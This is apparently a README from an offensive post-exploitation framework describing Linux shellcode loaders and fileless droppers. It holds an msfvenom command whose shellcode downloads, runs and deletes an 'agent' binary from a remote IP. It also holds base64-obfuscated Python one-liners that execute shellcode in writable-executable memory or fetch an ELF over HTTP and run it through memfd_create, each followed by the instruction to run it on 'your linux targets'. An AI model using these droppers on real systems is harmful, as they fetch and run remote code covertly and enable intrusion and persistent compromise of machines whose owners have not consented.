<!-- vim-markdown-toc GFM -->

* [Shellcode loader](#shellcode-loader)
    * [msfvenom](#msfvenom)
    * [Shellcode delivery](#shellcode-delivery)
* [Download an ELF and execute with memfd_create](#download-an-elf-and-execute-with-memfd_create)
* [Thanks](#thanks)

<!-- vim-markdown-toc -->

## Shellcode loader

### msfvenom

You can use `linux/x64/exec` payload to generate a shellcode that executes `lwp-download`, `curl`, or `wget`, or even a `python` one liner

example:

```text
$ msfvenom -b '\0' -e x64/xor -p linux/x64/exec CMD='lwp-download http://192.168.122.103/agent /dev/shm/agent && chmod 755 /dev/shm/agent && /dev/shm/agent;rm /dev/shm/agent;' -f raw -o shellcode.bin
[-] No platform was selected, choosing Msf::Module::Platform::Linux from the payload
[-] No arch selected, selecting arch: x64 from the payload
Found 1 compatible encoders
Attempting to encode payload with 1 iterations of x64/xor
x64/xor succeeded with size 207 (iteration=0)
x64/xor chosen with final size 207
Payload size: 207 bytes
Saved as: shellcode.bin
```

Normally `lwp-download` is installed in every Linux distribution, if not, try `python`

### Shellcode delivery

emp3r0r's shellcode delivery methods come from [https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)

> **Python** is a very popular interpreted programming language and, unlike GDB, is **commonly found in many default Linux deployments**.
>
> Its functionality can be extended with many modules including  ***ctypes*** , which provides C compatible data types and allows calling functions in DLLs or shared libraries. In other words,  ***ctypes\* enables** the construction of a C-like script, combining the power of external libraries and **direct access to kernel syscalls**.
>
> To run our shellcode in memory with Python, our script has to:
>
> - **load the \*libc\***  library into the Python process
> - **mmap() a new W+X memory** region for the shellcode
> - **copy the shellcode** into a newly allocated buffer
> - make the buffer 'callable' (**casting**)
> - and **call the buffer**

To use this dropper:

```text
# first format your shellcode
❯ xxd -i shellcode.bin | grep 0x | tr -d '[:space:]' | tr -d ',' | sed 's/0x/\\x/g' | tee shellcode.txt

# put your shellcode into shellcode.txt
❯ ./gen.py shellcode
[?] shellcode hex string (eg. \x00\x01): \x48\x31\xc0\x48\x31\xff\xb0\x39\x0f\x05\x48\x83\xf8\x00\x7f\x6c\x48\x31\xc0\x48\x31\xff\xb0\x39\x0f\x05\x48\x83\xf8\x00\x74\x2c\x48\x31\xff\x48\x89\xc7\x48\x31\xf6\x48\x31\xd2\x4d\x31\xd2\x48\x31\xc0\xb0\x3d\x0f\x05\x48\x31\xc0\xb0\x23\x6a\x0a\x6a\x14\x48\x89\xe7\x48\x31\xf6\x48\x31\xd2\x0f\x05\xe2\xc4\x48\x31\xd2\x48\x31\xc0\x52\x50\x48\xbf\x73\x64\x66\x6e\x6d\x6c\x64\x73\x57\x48\xbf\x00\x00\x2f\x74\x6d\x70\x2f\x61\x57\x48\x83\xc4\x02\x48\x89\xe7\x52\x57\x48\x89\xe6\x6a\x3b\x58\x99\x0f\x05\xcd\x03
echo "exec('CmltcG9ydCBjdHlwZXMKaW1wb3J0IHN5cwpmcm9tIGN0eXBlcy51dGlsIGltcG9ydCBmaW5kX2xpYnJhcnkKUFJPVF9SRUFEID0gMHgwMQpQUk9UX1dSSVRFID0gMHgwMgpQUk9UX0VYRUMgPSAweDA0Ck1BUF9QUklWQVRFID0gMFgwMgpNQVBfQU5PTllNT1VTID0gMFgyMApFTk9NRU0gPSAtMQpTSEVMTENPREUgPSAiXHg0OFx4MzFceGMwXHg0OFx4MzFceGZmXHhiMFx4MzlceDBmXHgwNVx4NDhceDgzXHhmOFx4MDBceDdmXHg2Y1x4NDhceDMxXHhjMFx4NDhceDMxXHhmZlx4YjBceDM5XHgwZlx4MDVceDQ4XHg4M1x4ZjhceDAwXHg3NFx4MmNceDQ4XHgzMVx4ZmZceDQ4XHg4OVx4YzdceDQ4XHgzMVx4ZjZceDQ4XHgzMVx4ZDJceDRkXHgzMVx4ZDJceDQ4XHgzMVx4YzBceGIwXHgzZFx4MGZceDA1XHg0OFx4MzFceGMwXHhiMFx4MjNceDZhXHgwYVx4NmFceDE0XHg0OFx4ODlceGU3XHg0OFx4MzFceGY2XHg0OFx4MzFceGQyXHgwZlx4MDVceGUyXHhjNFx4NDhceDMxXHhkMlx4NDhceDMxXHhjMFx4NTJceDUwXHg0OFx4YmZceDczXHg2NFx4NjZceDZlXHg2ZFx4NmNceDY0XHg3M1x4NTdceDQ4XHhiZlx4MDBceDAwXHgyZlx4NzRceDZkXHg3MFx4MmZceDYxXHg1N1x4NDhceDgzXHhjNFx4MDJceDQ4XHg4OVx4ZTdceDUyXHg1N1x4NDhceDg5XHhlNlx4NmFceDNiXHg1OFx4OTlceDBmXHgwNVx4Y2RceDAzIgpsaWJjID0gY3R5cGVzLkNETEwoZmluZF9saWJyYXJ5KCdjJykpCm1tYXAgPSBsaWJjLm1tYXAKbW1hcC5hcmd0eXBlcyA9IFtjdHlwZXMuY192b2lkX3AsIGN0eXBlcy5jX3NpemVfdCwKICAgICAgICAgICAgICAgICBjdHlwZXMuY19pbnQsIGN0eXBlcy5jX2ludCwgY3R5cGVzLmNfaW50LCBjdHlwZXMuY19zaXplX3RdCm1tYXAucmVzdHlwZSA9IGN0eXBlcy5jX3ZvaWRfcApwYWdlX3NpemUgPSBjdHlwZXMucHl0aG9uYXBpLmdldHBhZ2VzaXplKCkKc2Nfc2l6ZSA9IGxlbihTSEVMTENPREUpCm1lbV9zaXplID0gcGFnZV9zaXplICogKDEgKyBzY19zaXplL3BhZ2Vfc2l6ZSkKY3B0ciA9IG1tYXAoMCwgbWVtX3NpemUsIFBST1RfUkVBRCB8IFBST1RfV1JJVEUgfAogICAgICAgICAgICBQUk9UX0VYRUMsIE1BUF9QUklWQVRFIHwgTUFQX0FOT05ZTU9VUywKICAgICAgICAgICAgLTEsIDApCgppZiBjcHRyID09IEVOT01FTToKICAgIHN5cy5leGl0KCJtbWFwIikKCmlmIHNjX3NpemUgPD0gbWVtX3NpemU6CiAgICBjdHlwZXMubWVtbW92ZShjcHRyLCBTSEVMTENPREUsIHNjX3NpemUpCiAgICBzYyA9IGN0eXBlcy5DRlVOQ1RZUEUoY3R5cGVzLmNfdm9pZF9wLCBjdHlwZXMuY192b2lkX3ApCiAgICBjYWxsX3NjID0gY3R5cGVzLmNhc3QoY3B0ciwgc2MpCiAgICBjYWxsX3NjKE5vbmUpCg=='.decode('base64'))"|python


Run this one liner on your linux targets
```

## Download an ELF and execute with memfd_create

```text
❯ ./gen.py memfd_exec
[?] URL to your ELF binary: http://192.168.122.103/agent
[?] argv array to run your ELF (eg. 'ls', '-lah', '/tmp'): './agent', '-help'
echo "exec('CmltcG9ydCBjdHlwZXMKaW1wb3J0IHVybGxpYjIKZnJvbSBjdHlwZXMudXRpbCBpbXBvcnQgZmluZF9saWJyYXJ5CgpkID0gdXJsbGliMi51cmxvcGVuKCdodHRwOi8vMTkyLjE2OC4xMjIuMTAzL2FnZW50JykucmVhZCgpCmNvdW50ID0gbGVuKGQpCiMgbWVtZmRfY3JlYXRlCnN5c2NhbGwgPSBjdHlwZXMuQ0RMTChOb25lKS5zeXNjYWxsCnN5c2NhbGwucmVzdHlwZSA9IGN0eXBlcy5jX2ludApzeXNjYWxsLmFyZ3R5cGVzID0gW2N0eXBlcy5jX2xvbmcsIGN0eXBlcy5jX2NoYXJfcCwgY3R5cGVzLmNfdWludF0KZmQgPSBzeXNjYWxsKDMxOSwgJycsIDApCiMgd3JpdGUKc3lzY2FsbC5yZXN0eXBlID0gY3R5cGVzLmNfc3NpemVfdApzeXNjYWxsLmFyZ3R5cGVzID0gW2N0eXBlcy5jX2xvbmcsIGN0eXBlcy5jX2ludCwKICAgICAgICAgICAgICAgICAgICBjdHlwZXMuY192b2lkX3AsIGN0eXBlcy5jX3NpemVfdF0KcmVzID0gc3lzY2FsbCgxLCBmZCwgZCwgY291bnQpCiMgZXhlY3ZlCnN5c2NhbGwucmVzdHlwZSA9IGN0eXBlcy5jX2ludApzeXNjYWxsLmFyZ3R5cGVzID0gW2N0eXBlcy5jX2xvbmcsIGN0eXBlcy5jX2NoYXJfcCwgY3R5cGVzLlBPSU5URVIoCiAgICBjdHlwZXMuY19jaGFyX3ApLCBjdHlwZXMuUE9JTlRFUihjdHlwZXMuY19jaGFyX3ApXQpzdHJfYXJyID0gY3R5cGVzLmNfY2hhcl9wICogMgphcmd2ID0gc3RyX2FycigpCmFyZ3ZbOl0gPSBbJy4vYWdlbnQnLCAnLWhlbHAnXQpyZXMgPSBzeXNjYWxsKDU5LCAiL3Byb2Mvc2VsZi9mZC8iK3N0cihmZCksIGFyZ3YsIE5vbmUpCg=='.decode('base64'))"|python


Run this one liner on your linux targets
```

## Thanks

- [ikotler](https://github.com/ikotler/shellcode)
- [sektor7](https://blog.sektor7.net/#!res/2018/pure-in-memory-linux.md)
